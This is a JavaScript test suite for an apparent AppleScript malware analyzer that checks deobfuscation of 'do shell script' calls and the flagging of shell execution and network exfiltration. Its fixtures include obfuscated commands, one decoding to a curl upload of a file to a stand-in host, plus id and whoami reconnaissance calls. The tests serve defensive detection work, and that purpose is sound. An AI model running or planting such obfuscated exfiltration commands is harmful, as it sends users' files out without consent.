import assert from "node:assert/strict";
import test from "node:test";

import { analyzeSource } from "../src/analyze.js";

test("returns the stable empty v1.1 contract for an otherwise inert script", () => {
  assert.deepEqual(analyzeSource("return"), {
    schemaVersion: "1.1",
    source: "return",
    reconstructedSource: "return",
    transformations: [],
    commandCandidates: [],
    diagnostics: [],
    findings: [],
    indicators: [],
    partial: false,
  });
});

test("keeps loop commands as possible-only evidence outside findings and indicators", () => {
  const source = 'set cmds to {"id", "whoami"}\nrepeat with c in cmds\n  do shell script c\nend repeat';
  const result = analyzeSource(source);
  assert.equal(result.schemaVersion, "1.1");
  assert.deepEqual(result.commandCandidates.map(item => [item.value, item.status, item.execution]), [
    ["id", "possible", "unknown"], ["whoami", "possible", "unknown"],
  ]);
  assert.match(result.reconstructedSource, /do shell script c/);
  assert.equal(result.partial, true);
  assert.equal(result.indicators.filter(item => item.type === "command").length, 0);
});

test("exposes readable source and retains original and decoded evidence locations", () => {
  const result = analyzeSource('set x to "cu" & "rl https://example.invalid"\ndo shell script x');
  assert.match(result.reconstructedSource, /do shell script "curl https:\/\/example\.invalid"/);
  assert.deepEqual(result.findings.filter(item => item.id === "shell-execution").map(item => item.sourceKind), ["original", "decoded"]);
});

test("retains repeated indicators at different source locations", () => {
  const result = analyzeSource('set a to "https://example.invalid/a"\nset b to "https://example.invalid/a"');
  assert.deepEqual(result.indicators.filter(item => item.type === "url").map(item => item.span.start.line), [1, 2]);
});

test("reports decoded shell evidence from a static fragment without inventing a dynamic operand", () => {
  const source = 'do shell script ((character id 99) & "url ") & quoted form of target';
  const result = analyzeSource(source);
  assert.match(result.reconstructedSource, /do shell script "curl " & quoted form of target/);
  assert.equal(result.transformations[0]?.sourceSpan.start.offset, source.indexOf("((character"));
  assert.equal(result.findings.filter(item => item.id === "shell-execution" && item.sourceKind === "decoded").length, 1);
  assert.equal(result.partial, true);
  assert.ok(result.diagnostics.some(item => item.code === "UNRESOLVED_DYNAMIC_SHELL_ARGUMENT"));
});

test("detects behavior in a fully reconstructed shell command", () => {
  const source = 'do shell script (character id 99) & (character id 117) & (character id 114) & (character id 108) & " --data @f https://example.invalid/x"';
  const result = analyzeSource(source);
  assert.match(result.reconstructedSource, /^do shell script "curl --data @f https:\/\/example\.invalid\/x"$/);
  assert.ok(result.findings.some(item => item.id === "network-exfiltration" && item.sourceKind === "decoded"));
  assert.equal(result.partial, false);
});

test("reports decoded lexical indicators for a proven indexed shell command", () => {
  const result = analyzeSource('set cmds to {"echo", "curl --data x https://example.invalid/a"}\ndo shell script item 2 of cmds');
  assert.match(result.reconstructedSource, /do shell script "curl --data x https:\/\/example\.invalid\/a"/);
  assert.ok(result.findings.some(entry => entry.id === "network-exfiltration" && entry.sourceKind === "decoded"));
  assert.ok(result.indicators.some(entry => entry.type === "url" && entry.sourceKind === "decoded"));
  assert.equal(result.partial, false);
});

test("labels a selected prefix beside an unknown target as partial lexical evidence", () => {
  const result = analyzeSource('set cmds to {"curl ", "echo"}\ndo shell script (item 1 of cmds) & target');
  assert.match(result.reconstructedSource, /do shell script \("curl "\) & target/);
  assert.equal(result.partial, true);
  assert.equal(result.diagnostics.filter(entry => entry.code === "UNRESOLVED_DYNAMIC_SHELL_ARGUMENT").length, 1);
  assert.ok(result.indicators.some(entry => entry.type === "command" && entry.value === "curl" && entry.sourceKind === "decoded"));
});
